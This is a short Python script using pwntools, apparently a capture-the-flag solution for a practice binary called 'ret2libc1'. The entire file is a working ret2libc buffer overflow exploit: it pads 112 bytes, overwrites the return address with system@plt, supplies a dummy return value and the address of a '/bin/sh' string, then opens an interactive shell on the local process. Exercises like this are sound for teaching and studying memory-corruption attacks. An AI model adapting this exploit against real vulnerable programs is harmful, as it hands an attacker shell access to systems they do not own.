
from pwn import *
context.arch = 'i386'
context.log_level = 'debug'

p = process('./ret2libc1')

system_plt = 0x08048460
binsh      = 0x08048720

payload  = b'A' * 112
payload += p32(system_plt)    
payload += p32(0xdeadbeef)     
payload += p32(binsh)          

p.sendline(payload)
p.interactive()



